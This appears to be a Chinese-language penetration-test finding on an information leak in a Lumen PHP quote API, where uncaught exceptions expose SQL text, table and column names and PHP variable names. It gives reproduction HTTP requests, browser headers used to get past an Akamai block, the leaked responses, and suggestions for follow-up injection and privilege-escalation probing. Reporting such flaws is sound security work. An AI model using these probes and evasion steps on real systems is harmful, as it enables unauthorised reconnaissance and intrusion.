# Lumen 报价 API 未屏蔽异常消息（信息泄露 / 攻击面建模）

## 结论
`/cotiz/api/public/` 下的 Lumen 应用把**未捕获异常的 message 原样写进响应体**：
- 业务 SQL 异常 → 完整 SQL 语句 + 表名 + 列名 + 查询结构；
- 参数/变量访问异常 → PHP 内部错误文本（`Undefined index:` / `Undefined variable:`）。

低危，但能零凭证确认 ORM、表结构、控制器字段名，直接喂给后续注入/越权/参数爆破。
**注意：这是信息泄露，不是注入。** 同类字段实测为参数化绑定，不要拿 SQL 回显当注入证据。

## 前置条件
1. 目标有独立的 API 前缀（本例 `/<app>/api/public/`），且回显内容为 JSON 或纯文本异常消息。
2. 请求必须带**完整 Chrome 头集**并用 **HTTP/2**，否则被 Akamai 返回
   `403 Solicitud bloqueada`（这是最容易误判为"接口不存在"的坑）。
3. 无需 Cookie / Authorization / 会话。

## 复现步骤

### ① 让服务端把完整 SQL 吐出来
```http
GET /cotiz/api/public/cotizadores/1/productos HTTP/2
Host: <TARGET_HOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Sec-Ch-Ua: "Chromium";v="152", "Not?A_Brand";v="24", "Google Chrome";v="152"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-Dest: document
Upgrade-Insecure-Requests: 1
```
实际回显（HTTP 200）：
```json
{"status":"error","message":"SQLSTATE[42S22]: Column not found: 1054 Unknown column 'cotizadorId' in 'where clause' (SQL: select * from `productos` where `cotizadorId` = 1)"}
```
判据：body 中出现 `SQLSTATE[...]` + `(SQL: select ... )` ⇒ 命中。可读出
表名 `productos`、字段名 `cotizadorId`、查询形态（`select * ... where ...`）。

### ② 让服务端吐出未捕获的 PHP 异常
```http
POST /cotiz/api/public/cotizadores/lead HTTP/2
Host: <TARGET_HOST>
Content-Type: application/json;charset=UTF-8
Origin: https://<TARGET_HOST>
Referer: https://<TARGET_HOST>/cotiz/
（其余浏览器头同上）

{}
```
实际回显（HTTP 500）：
```
Undefined index: cotizador
```

### ③ 用参数矩阵继续反推控制器内部结构
```http
POST /cotiz/api/public/cotizadores/lead HTTP/2
（同上头）

{"cotizador":"hogar"}
```
实际回显（HTTP 500）：
```
Undefined variable: validator
```
含义：`cotizador` 这个下标存在后代码走到 `$validator` 未初始化分支，
说明该分支缺依赖注入/构造 —— 顺带暴露了内部变量名。

## 判读与后续利用
- 拿到表名/列名后，可对 `productos`、`cotizadores` 等表做参数矩阵与布尔差分，
  但**先用对照实验区分"SQL 回显"与"SQL 注入"**：改参数值后比对 SQL 文本是否随之变化，
  文本变化才是拼接。
- 拿到 `Undefined index:` 的参数名，可直接补全该接口的必填参数，进入更深业务分支。
- 拿到 `Undefined variable:` 说明存在未初始化变量分支，可能是后续越权/逻辑漏洞入口。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| `403 Solicitud bloqueada` | 缺 Sec-Ch-Ua / Sec-Fetch-* 头，或用了 HTTP/1.1 |
| 404 | API 前缀不对（不是 `/<app>/api/public/`） |
| 通用错误页 / `{"message":"Server Error"}` | 已关 `APP_DEBUG` + 注册了统一异常处理器，本条不成立 |
| 200 但无 SQL | 该路由本次未触发 SQL 异常，换 ID / 加不存在字段再试 |